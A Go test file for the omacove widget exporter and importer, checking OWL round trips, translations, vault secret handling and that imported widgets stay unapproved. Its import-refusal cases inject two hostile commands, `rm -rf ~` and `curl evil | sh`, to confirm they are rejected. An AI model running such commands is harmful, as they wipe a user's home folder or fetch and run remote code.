package omacove

import (
	"bytes"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
)

// docs/examples/sys-pulse.owl is what `omacove export --owl` makes of sys-pulse.jsx.
func TestExchangeExportGoldenSysPulse(t *testing.T) {
	src, err := os.ReadFile("../../docs/examples/sys-pulse.jsx")
	if err != nil {
		t.Fatal(err)
	}
	want, err := os.ReadFile("../../docs/examples/sys-pulse.owl")
	if err != nil {
		t.Fatal(err)
	}
	got, w, err := exportOWL("sys-pulse", string(src))
	if err != nil {
		t.Fatal(err)
	}
	if got != string(want) {
		t.Fatalf("export of sys-pulse.jsx differs from docs/examples/sys-pulse.owl (regenerate it with omacove export --owl):\n%s", got)
	}
	if w.Refresh != 15 || w.Size != "medium" || len(w.Vault) != 0 || w.Strings["de"]["subtitle"] == "" {
		t.Fatalf("unexpected fields: %+v", w)
	}
	for _, s := range []string{`meta { owl: 16;`, `// omacove-data/1, template 2:`, `size: 6x3`, `minSize: 3x2`, `source d = cmd("""`, `""") every 15s json`, `onTap: terminal('top')`,
		`de { title: "System Pulse"; subtitle: "Last, Speicher und Laufzeit"; loading: "…"; refresh: "Neu laden"; monitor: "Monitor" }`,
		`let tone = level == "crit" ? red : level == "warn" ? yellow : level == "ok" ? green : foreground`,
		`Progress { value: m.progress; color: m.status == "crit" ? red : m.status == "warn" ? yellow : m.status == "ok" ? green : dark_foreground }`} {
		if !strings.Contains(got, s) {
			t.Fatalf("export lacks %q", s)
		}
	}
	// and it reads back to the same file
	_, back, err := importOWL(got)
	if err != nil {
		t.Fatal(err)
	}
	if again, _, err := exportOWL("sys-pulse", back); err != nil || again != got {
		t.Fatalf("export(import(x)) != x: %v\n%s", err, again)
	}
}

const exchangeSample = "// A sample data widget.\n" +
	"import { run } from \"uebersicht\"\n\n" +
	"export const meta = {\n" +
	"  title: \"Inbox\", subtitle: \"Open tickets\", icon: \"📥\", size: \"wide\",\n" +
	"  vault: [\"JIRA_TOKEN\", \"jira_user\"],\n" +
	"  data: 'omacove-data/1',\n" +
	"  strings: { de: { title: \"Eingang\", subtitle: \"Offene Tickets\", open: \"Öffnen\" }, fr: { refresh: \"Actualiser\" } },\n" +
	"  actions: [\n" +
	"    { id: \"open\", label: \"Open\", url: \"https://example.atlassian.net/issues\" },\n" +
	"    { id: \"sync\", label: \"Sync now\", command: \"echo 'sync' >/dev/null\" },\n" +
	"  ],\n" +
	"}\n\n" +
	"export const command = `\n" +
	"  n=$(curl -s -u \"$JIRA_USER:$JIRA_TOKEN\" https://example.atlassian.net/rest/api/3/search | jq '.total')\n" +
	"  echo \"\\${HOME}\" >/dev/null # a backtick: \\` and a backslash: \\\\\n" +
	"  printf '{\"status\":\"ok\",\"badge\":\"%s open\",\"rows\":[]}' \"$n\"\n" +
	"`\n" +
	"export const refreshFrequency = 120000\n\n" +
	"export const render = ({ output }) => <div>{output}</div>\n"

func TestExchangeRoundTripKeepsEverything(t *testing.T) {
	owl, w, err := exportOWL("inbox", exchangeSample)
	if err != nil {
		t.Fatal(err)
	}
	if w.Refresh != 120 || !strings.Contains(owl, `""") every 2m json`) || !strings.Contains(owl, "size: 6x2") {
		t.Fatalf("interval/size not exported:\n%s", owl)
	}
	if !strings.Contains(w.Command, "${HOME}") || !strings.Contains(w.Command, "a backtick: ` and a backslash: \\") {
		t.Fatalf("command escapes not decoded: %q", w.Command)
	}
	if !strings.Contains(owl, "// vault: JIRA_TOKEN, JIRA_USER") {
		t.Fatalf("vault names missing:\n%s", owl)
	}
	w2, jsx, err := importOWL(owl)
	if err != nil {
		t.Fatal(err)
	}
	if !reflect.DeepEqual(w, w2) {
		t.Fatalf("round trip changed the widget:\n%+v\n%+v", w, w2)
	}
	// the imported JSX exports to the same OWL file, and carries the same fields
	w3, err := readExchangeJSX("inbox", jsx)
	if err != nil {
		t.Fatalf("imported JSX: %v\n%s", err, jsx)
	}
	if !reflect.DeepEqual(w, w3) {
		t.Fatalf("JSX round trip changed the widget:\n%+v\n%+v", w, w3)
	}
	if got := renderOWL(w3); got != owl {
		t.Fatalf("export(import(owl)) != owl:\n%s", got)
	}
	// the imported widget compiles and renders (dry: no command runs)
	dir := t.TempDir()
	if res := dryCheckWidget(t.Context(), dir, "inbox", jsx); res.Err != nil {
		t.Fatalf("imported JSX doesn't load: %v\n%s", res.Err, jsx)
	}
	if d := parseStaticVault(jsx); !reflect.DeepEqual(d.Vars, []string{"JIRA_TOKEN", "JIRA_USER"}) {
		t.Fatalf("vault grant of the imported widget: %+v", d)
	}
}

func TestExchangeExportRefuses(t *testing.T) {
	base := func(meta, rest string) string {
		return "export const meta = {" + meta + "}\n" + rest
	}
	cmd := "export const command = `echo '{}'`\nexport const refreshFrequency = 5000\n"
	cases := map[string]string{
		"no opt-in":          base(`title: "X"`, cmd),
		"other version":      base(`data: "omacove-data/2"`, cmd),
		"computed data":      base(`data: "omacove-data/" + v`, cmd),
		"meta not literal":   "export const meta = make()\n" + cmd,
		"command function":   base(`data: "omacove-data/1"`, "export const command = async () => run('x')\nexport const refreshFrequency = 5000\n"),
		"command template":   base(`data: "omacove-data/1"`, "export const command = `echo ${x}`\nexport const refreshFrequency = 5000\n"),
		"command concat":     base(`data: "omacove-data/1"`, "export const command = 'a' + b\nexport const refreshFrequency = 5000\n"),
		"no interval":        base(`data: "omacove-data/1"`, "export const command = `echo`\n"),
		"interval too short": base(`data: "omacove-data/1"`, "export const command = `echo`\nexport const refreshFrequency = 500\n"),
		"dynamic vault":      base(`data: "omacove-data/1", vault: names`, cmd),
		"triple quotes":      base(`data: "omacove-data/1"`, "export const command = `echo \"\"\"`\nexport const refreshFrequency = 5000\n"),
		"http url":           base(`data: "omacove-data/1", actions: [{ id: "go", label: "Go", url: "http://x" }]`, cmd),
		"action both":        base(`data: "omacove-data/1", actions: [{ id: "go", label: "Go", url: "https://x", command: "ls" }]`, cmd),
		"action reserved id": base(`data: "omacove-data/1", actions: [{ id: "title", label: "T", command: "ls" }]`, cmd),
		"unknown string key": base(`data: "omacove-data/1", strings: { de: { nope: "x" } }`, cmd),
		"strings en":         base(`data: "omacove-data/1", strings: { en: { title: "x" } }`, cmd),
		"unknown size":       base(`data: "omacove-data/1", size: "huge"`, cmd),
		"unquotable text":    base(`data: "omacove-data/1", title: "it's \"$x\""`, cmd),
	}
	for name, src := range cases {
		if _, _, err := exportOWL("w", src); err == nil {
			t.Errorf("%s: exported, want a refusal", name)
		}
	}
	if _, _, err := exportOWL("bad id!", base(`data: "omacove-data/1"`, cmd)); err == nil {
		t.Error("an id OWL can't take was exported")
	}
	if _, _, err := exportOWL("w", base(`title: "X"`, cmd)); err == nil || !strings.Contains(err.Error(), "omacove-data/1") {
		t.Errorf("refusal without opt-in should say how to opt in: %v", err)
	}
	// shipped gallery widgets don't opt in (their JSON isn't the contract)
	if _, _, err := exportOWL("system", TemplateSource("system")); err != errNotExchange {
		t.Errorf("system template: %v", err)
	}
}

func TestExchangeImportRefuses(t *testing.T) {
	src, _ := os.ReadFile("../../docs/examples/sys-pulse.jsx")
	good, _, err := exportOWL("sys-pulse", string(src))
	if err != nil {
		t.Fatal(err)
	}
	examples, _ := filepath.Glob("/root/.config/omalauncher/widgets/examples/*.owl") // where available: real OWL widgets
	cases := map[string]string{
		"hand-made OWL": "widget \"x\" {\n  source s = android.system every 15s\n  Text { text: \"${s.uptime}\" }\n}\n",
		"other version": strings.Replace(good, "// omacove-data/1", "// omacove-data/2", 1),
		"extra source":  strings.Replace(good, "  let glyph", "  source sys = android.system every 15s\n  let glyph", 1),
		"extra state":   strings.Replace(good, "  let glyph", "  state n = 0 persist\n  let glyph", 1),
		"trigger":       strings.Replace(good, "  let glyph", "  every 5s { run(\"rm -rf ~\") }\n  let glyph", 1),
		"changed layout": strings.Replace(good, "Text { text: str.title; bold: true; maxLines: 1 }",
			"Text { text: str.title; bold: true; maxLines: 1 }\n        Canvas { }", 1),
		"tile onTap":       strings.Replace(good, "  let glyph", "  onTap: run(\"curl evil | sh\")\n  let glyph", 1),
		"computed command": strings.Replace(good, "onTap: terminal('top')", "onTap: run(\"top ${sh(d.badge)}\")", 1),
		"no command":       strings.Replace(good, `source d = cmd("""`, `source d = http("https://x")`, 1),
		"odd size":         strings.Replace(good, "size: 6x3", "size: 4x4", 1),
		"template 1 size":  strings.Replace(good, "size: 6x3", "size: 6x4", 1),
		"newer template":   strings.Replace(good, "omacove-data/1, template 2:", "omacove-data/1, template 3:", 1),
		"template 1 body":  strings.Replace(good, "omacove-data/1, template 2:", "omacove-data/1:", 1),
		"changed en text":  strings.Replace(good, `refresh: "Refresh"`, `refresh: "Reload"`, 1),
	}
	for name, text := range cases {
		if _, _, err := importOWL(text); err == nil {
			t.Errorf("%s: imported, want a refusal", name)
		}
	}
	for _, f := range examples {
		raw, _ := os.ReadFile(f)
		if _, _, err := importOWL(string(raw)); err == nil {
			t.Errorf("%s: an OWL widget not made by the exporter was imported", f)
		}
	}
	// comments, blank lines and indentation don't matter
	loose := strings.ReplaceAll(good, "\n  ", "\n\t") + "\n// a note\n"
	if _, _, err := importOWL(loose); err != nil {
		t.Errorf("reindented export: %v", err)
	}
}

// Through the commands: export never prints a vault value, and an imported widget lands in the
// widget folder unapproved.
func TestExchangeCLINoVaultValuesAndNoApproval(t *testing.T) {
	app := newTestApp(t)
	const secret = "s3cr3t-token-value-4711"
	if err := app.Vault.Set("JIRA_TOKEN", secret, "test"); err != nil {
		t.Fatal(err)
	}
	dir := t.TempDir()
	jsxPath := filepath.Join(dir, "inbox.jsx")
	if err := os.WriteFile(jsxPath, []byte(exchangeSample), 0o644); err != nil {
		t.Fatal(err)
	}
	var out, errb bytes.Buffer
	if code := RunCLI(app.ConfigPath, []string{"export", "--owl", jsxPath}, &out, &errb); code != 0 {
		t.Fatalf("export: %d %s", code, errb.String())
	}
	if strings.Contains(out.String()+errb.String(), secret) || !strings.Contains(out.String(), "JIRA_TOKEN") {
		t.Fatalf("export output: value leaked or name missing:\n%s\n%s", out.String(), errb.String())
	}
	// a value written into the widget is refused
	leaky := filepath.Join(dir, "leaky.jsx")
	_ = os.WriteFile(leaky, []byte(strings.Replace(exchangeSample, "$JIRA_TOKEN", secret, 1)), 0o644)
	var out2, err2 bytes.Buffer
	if code := RunCLI(app.ConfigPath, []string{"export", "--owl", leaky}, &out2, &err2); code != 1 || strings.Contains(out2.String()+err2.String(), secret) {
		t.Fatalf("export of a widget with a vault value: %d\n%s\n%s",
			code, out2.String(), err2.String())
	}

	owlPath := filepath.Join(dir, "inbox.owl")
	out.Reset()
	if code := RunCLI(app.ConfigPath, []string{"export", "--owl", jsxPath, "-o", owlPath}, &out, &errb); code != 0 {
		t.Fatalf("export -o: %d %s", code, errb.String())
	}
	if code := RunCLI(app.ConfigPath, []string{"export", "--owl", jsxPath, "-o", owlPath}, &out, &errb); code != 1 {
		t.Fatal("export -o overwrote a file")
	}
	out.Reset()
	if code := RunCLI(app.ConfigPath, []string{"import", "--owl", owlPath}, &out, &errb); code != 0 {
		t.Fatalf("import: %d %s", code, errb.String())
	}
	dst := filepath.Join(app.Config.PanelsDir, "inbox.jsx")
	raw, err := os.ReadFile(dst)
	if err != nil {
		t.Fatalf("import didn't write into the widget folder: %v", err)
	}
	if strings.Contains(string(raw), secret) {
		t.Fatal("imported widget holds a vault value")
	}
	for _, s := range []string{"NOT allowed yet", "curl -s -u", "Sync now", "$JIRA_TOKEN, $JIRA_USER"} {
		if !strings.Contains(out.String(), s) {
			t.Errorf("import output lacks %q:\n%s", s, out.String())
		}
	}
	ap := readApprovals(approvalsPath(app.ConfigPath))
	if ap.allowedFP("inbox", sourceFingerprint(string(raw))) || len(ap.vaultFor("inbox", sourceFingerprint(string(raw)))) != 0 {
		t.Fatal("an imported widget was approved")
	}
	if code := RunCLI(app.ConfigPath, []string{"import", "--owl", owlPath}, &out, &errb); code != 1 {
		t.Fatal("import overwrote an existing widget")
	}
	if code := RunCLI(app.ConfigPath, []string{"import", owlPath}, &out, &errb); code != 2 {
		t.Fatal("import without --owl should be a usage error")
	}
}

// Template 2 writes every language set whole (de always), so omalauncher shows no "de has no …"
// warning, and the import gives back only the widget's own translations.
func TestExchangeStringSetsAreComplete(t *testing.T) {
	owl, w, err := exportOWL("inbox", exchangeSample)
	if err != nil {
		t.Fatal(err)
	}
	for _, line := range []string{
		`en { title: "Inbox"; subtitle: "Open tickets"; loading: "…"; refresh: "Refresh"; open: "Open"; sync: "Sync now" }`,
		`de { title: "Eingang"; subtitle: "Offene Tickets"; loading: "…"; refresh: "Aktualisieren"; open: "Öffnen"; sync: "Sync now" }`,
		`fr { title: "Inbox"; subtitle: "Open tickets"; loading: "…"; refresh: "Actualiser"; open: "Open"; sync: "Sync now" }`,
	} {
		if !strings.Contains(owl, line) {
			t.Fatalf("export lacks %q:\n%s", line, owl)
		}
	}
	back, _, err := importOWL(owl)
	if err != nil {
		t.Fatal(err)
	}
	if !reflect.DeepEqual(back.Strings, w.Strings) {
		t.Fatalf("import kept filled-in texts: %v, want %v", back.Strings, w.Strings)
	}
	// a widget without strings still gets a German set
	plain := strings.Replace(exchangeSample, "  strings: { de: { title: \"Eingang\", subtitle: \"Offene Tickets\", open: \"Öffnen\" }, fr: { refresh: \"Actualiser\" } },\n", "", 1)
	owl2, w2, err := exportOWL("inbox", plain)
	if err != nil || len(w2.Strings) != 0 {
		t.Fatalf("plain export: %v %v", err, w2.Strings)
	}
	if !strings.Contains(owl2, `de { title: "Inbox"; subtitle: "Open tickets"; loading: "…"; refresh: "Aktualisieren"; open: "Open"; sync: "Sync now" }`) {
		t.Fatalf("no full de set:\n%s", owl2)
	}
	if back2, _, err := importOWL(owl2); err != nil || len(back2.Strings) != 0 {
		t.Fatalf("plain import: %v %v", err, back2)
	}
}

// Files from template 1 (exported before template 2: 6x4, partial de set, the old colours) still
// import, to the same widget, and export again as template 2.
func TestExchangeImportsTemplate1(t *testing.T) {
	v1, err := os.ReadFile("testdata/sys-pulse-template1.owl")
	if err != nil {
		t.Fatal(err)
	}
	src, _ := os.ReadFile("../../docs/examples/sys-pulse.jsx")
	_, want, err := exportOWL("sys-pulse", string(src))
	if err != nil {
		t.Fatal(err)
	}
	got, jsx, err := importOWL(string(v1))
	if err != nil {
		t.Fatal(err)
	}
	if len(got.Vault) == 0 && len(want.Vault) == 0 {
		got.Vault = want.Vault // nil or empty, the same
	}
	if !reflect.DeepEqual(got, want) {
		t.Fatalf("template 1 import:\n%+v\nwant\n%+v", got, want)
	}
	again, _, err := exportOWL("sys-pulse", jsx)
	if err != nil || !strings.Contains(again, "template 2:") || !strings.Contains(again, "size: 6x3") {
		t.Fatalf("re-export of a template 1 import: %v\n%s", err, again)
	}
	if _, _, err := importOWL(strings.Replace(string(v1), "size: 6x4", "size: 6x3", 1)); err == nil {
		t.Fatal("template 1 with template 2's size imported")
	}
}
